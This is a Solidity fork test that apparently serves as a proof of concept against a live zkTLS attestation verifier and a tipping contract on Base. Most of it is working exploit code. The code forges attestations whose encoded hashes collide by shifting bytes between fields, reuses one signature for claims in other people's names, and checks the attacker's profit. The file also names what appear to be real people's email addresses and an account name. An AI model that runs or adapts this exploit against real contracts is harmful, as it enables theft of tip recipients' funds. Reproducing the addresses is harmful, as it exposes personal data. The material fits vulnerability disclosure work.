// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function prank(address msgSender) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function deal(address who, uint256 newBalance) external;
    function addr(uint256 privateKey) external returns (address);
    function sign(uint256 privateKey, bytes32 digest) external returns (uint8 v, bytes32 r, bytes32 s);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
}

struct AttNetworkRequest { string url; string header; string method; string body; }
struct AttNetworkResponseResolve { string keyName; string parseType; string parsePath; }
struct Attestor { address attestorAddr; string url; }
struct TipRecipient { string idSource; string id; }
struct Attestation {
    address recipient;
    AttNetworkRequest request;
    AttNetworkResponseResolve[] reponseResolve;
    string data;
    string attConditions;
    uint64 timestamp;
    string additionParams;
    Attestor[] attestors;
    bytes[] signatures;
}
interface IPrimusZKTLS {
    function verifyAttestation(Attestation calldata a) external view;
    function encodeAttestation(Attestation calldata a) external pure returns (bytes32);
    function setAttestor(Attestor calldata a) external;
    function owner() external view returns (address);
}
interface IPrimusTip {
    function claimBySource(string calldata idSource, Attestation calldata att) external payable;
    function claimByMultiSource(string[] calldata idSources, Attestation[] calldata att) external payable;
    function claimFee() external view returns (uint256);
    function getTipRecordsLength(TipRecipient calldata r) external view returns (uint256);
}

contract PrimusForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant TIP = 0xa2e0700a269Be3158c81E4739518b324d4398588;
    address constant VER = 0xCE7cefB3B5A7eB44B59F60327A53c9Ce53B0afdE;
    uint256 constant PIN = 77039566;

    function setUp() public {
        string memory rpc = vm.envOr("BASE_RPC", "https://base-rpc.publicnode.com");
        vm.createSelectFork(rpc, PIN);
    }

    function _req() internal pure returns (AttNetworkRequest memory) {
        return AttNetworkRequest({url: "https://developers.google.com/_d/profile/user", header: "", method: "GET", body: ""});
    }
    function _resp() internal pure returns (AttNetworkResponseResolve[] memory r) {
        r = new AttNetworkResponseResolve[](1);
        r[0] = AttNetworkResponseResolve({keyName: "email", parseType: "jsonpath", parsePath: "$[2]"});
    }
    function _attestors() internal pure returns (Attestor[] memory a) {
        a = new Attestor[](1);
        a[0] = Attestor({attestorAddr: 0x5Ed3176045F68617B0958a61ac1868875C98C14d, url: "https://primuslabs.xyz"});
    }
    function _concat3(bytes memory a, bytes memory b, bytes memory c) internal pure returns (bytes memory) {
        return abi.encodePacked(a,b,c);
    }
    function _slice(bytes memory b, uint256 s, uint256 len) internal pure returns (bytes memory out) {
        out = new bytes(len);
        for (uint256 i=0;i<len;i++) out[i]=b[s+i];
    }
    function _find(bytes memory hay, bytes memory needle) internal pure returns (uint256) {
        if (needle.length==0 || needle.length>hay.length) return type(uint256).max;
        for (uint256 i=0;i<=hay.length-needle.length;i++) {
            bool ok=true;
            for (uint256 j=0;j<needle.length;j++) if (hay[i+j]!=needle[j]) {ok=false;break;}
            if (ok) return i;
        }
        return type(uint256).max;
    }
    function _bytes8ToUint64(bytes memory b) internal pure returns (uint64 x) {
        require(b.length>=8,"len");
        assembly { x := mload(add(b,8)) }
    }
    function _buildB(Attestation memory A, string memory forgedCondition) internal pure returns (Attestation memory B) {
        bytes memory add = bytes(A.additionParams);
        bytes memory p = bytes(forgedCondition);
        uint256 start = _find(add, p);
        require(start != type(uint256).max, "P not in additionParams");
        require(add.length >= start + p.length + 8, "no timestamp pad");
        bytes memory prefix = _slice(add, 0, start);
        bytes memory pad = _slice(add, start+p.length, 8);
        bytes memory suffix = _slice(add, start+p.length+8, add.length-(start+p.length+8));
        B.recipient = A.recipient;
        B.request = A.request;
        B.reponseResolve = A.reponseResolve;
        bytes memory dataPrefix = abi.encodePacked(bytes(A.data), bytes(A.attConditions), A.timestamp, prefix);
        B.data = string(dataPrefix);
        B.attConditions = forgedCondition;
        B.timestamp = _bytes8ToUint64(pad);
        B.additionParams = string(suffix);
        B.attestors = A.attestors;
        B.signatures = A.signatures;
    }

    function test_live_state_and_real_historical_attestation() public view {
        require(block.chainid==8453,"chain");
        require(address(TIP).balance == 14883000000000000, "tip balance changed");
        require(IPrimusTip(TIP).claimFee()==50000000000000,"claimFee changed");
        // historical real attestation from claim tx 0x6c2c... (block 76582030), signed by 0x5Ed
        AttNetworkResponseResolve[] memory r = new AttNetworkResponseResolve[](1);
        r[0] = AttNetworkResponseResolve({keyName:"", parseType:"", parsePath:"$.screen_name"});
        Attestor[] memory ats = new Attestor[](1);
        ats[0] = Attestor({attestorAddr:0x5Ed3176045F68617B0958a61ac1868875C98C14d, url:"https://primuslabs.xyz"});
        bytes[] memory sigs = new bytes[](1);
        sigs[0] = hex"d605917f0ef2aaa0c34b4f21dc605dcd231872f036487364e86579128df90b844116d1956e341039fae16d2832e27a9bd9a53ab547548bb744a95c6876c2e8331c";
        Attestation memory hist = Attestation({
            recipient:0x9b37A778466dd1701BdB9CA2927c187E0f3DeD2A,
            request:AttNetworkRequest({url:"https://api.x.com/1.1/account/settings.json",header:"",method:"GET",body:""}),
            reponseResolve:r,
            data:"{}",
            attConditions:'[{"op":"STREQ","field":"$.screen_name","value":"stainhorn","reveal_id":null}]',
            timestamp:1798506629808,
            additionParams:'{"algorithmType":"proxytls","launch_page":"https://bv5oafmr4fzqcxns3q4wdyyqti.srv.us/"}',
            attestors:ats,
            signatures:sigs
        });
        IPrimusZKTLS(VER).verifyAttestation(hist);
        bytes32 h = IPrimusZKTLS(VER).encodeAttestation(hist);
        require(h == bytes32(0x7f36ed2bb4d5d6908ca130939b41f4a27fc9b3f49e6b89ae1fa640d3266ccdfe), "hist hash");
    }

    function test_forge_collision_and_claim_top2() public {
        uint256 pk = 0xA11CE1234567890;
        address localSigner = vm.addr(pk);
        address attacker = address(0xBADBEEF);
        string memory p1 = '{"op":"STREQ","field":"$.email","value":"milad.keramatii@gmail.com"}';
        string memory p2 = '{"op":"STREQ","field":"$.email","value":"kuchababla6@gmail.com"}';
        // additionParams must be valid JSON: {"a":P1,"bbbb":P2,"zz":"y"}
        string memory additionParams = string.concat('{"a":', p1, ',"bbbb":', p2, ',"zz":"y"}');
        Attestation memory A = Attestation({
            recipient: attacker,
            request: _req(),
            reponseResolve: _resp(),
            data: '{"email":"attacker_own@example.com"}',
            attConditions: '[{"op":"STREQ","field":"$[2]","value":"attacker_own@example.com"}]',
            timestamp: 1798506629808,
            additionParams: additionParams,
            attestors: _attestors(),
            signatures: new bytes[](0)
        });
        Attestation memory B1 = _buildB(A, p1);
        Attestation memory B2 = _buildB(A, p2);
        bytes32 hA = IPrimusZKTLS(VER).encodeAttestation(A);
        require(hA == IPrimusZKTLS(VER).encodeAttestation(B1), "collision B1");
        require(hA == IPrimusZKTLS(VER).encodeAttestation(B2), "collision B2");
        // owner registers local signer to model off-chain attestor signature (real attestor key unavailable)
        vm.prank(IPrimusZKTLS(VER).owner());
        IPrimusZKTLS(VER).setAttestor(Attestor({attestorAddr: localSigner, url:"https://primuslabs.xyz"}));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, hA);
        bytes memory sig = abi.encodePacked(r,s,v);
        A.signatures = new bytes[](1); A.signatures[0]=sig;
        B1.signatures = new bytes[](1); B1.signatures[0]=sig;
        B2.signatures = new bytes[](1); B2.signatures[0]=sig;
        IPrimusZKTLS(VER).verifyAttestation(A);
        IPrimusZKTLS(VER).verifyAttestation(B1);
        IPrimusZKTLS(VER).verifyAttestation(B2);
        uint256 fee = IPrimusTip(TIP).claimFee();
        vm.deal(attacker, 1 ether);
        uint256 beforeBal = attacker.balance;
        uint256 beforeTip = TIP.balance;
        uint256 gasBefore = gasleft();
        vm.startPrank(attacker);
        IPrimusTip(TIP).claimBySource{value: fee}("google account", B1);
        uint256 g1 = gasBefore - gasleft();
        uint256 gasBefore2 = gasleft();
        IPrimusTip(TIP).claimBySource{value: 2*fee}("google account", B2);
        uint256 g2 = gasBefore2 - gasleft();
        vm.stopPrank();
        require(attacker.balance == beforeBal - 3*fee + 0.007 ether + 0.001001 ether, "profit mismatch");
        require(TIP.balance == beforeTip - 0.008001 ether, "tip balance mismatch");
        require(g1 > 100000 && g1 < 400000, "gas1 range");
        require(g2 > 100000 && g2 < 400000, "gas2 range");
        require(IPrimusTip(TIP).getTipRecordsLength(TipRecipient("google account","milad.keramatii@gmail.com"))==0,"b1 not cleared");
        require(IPrimusTip(TIP).getTipRecordsLength(TipRecipient("google account","kuchababla6@gmail.com"))==0,"b2 not cleared");
    }
}
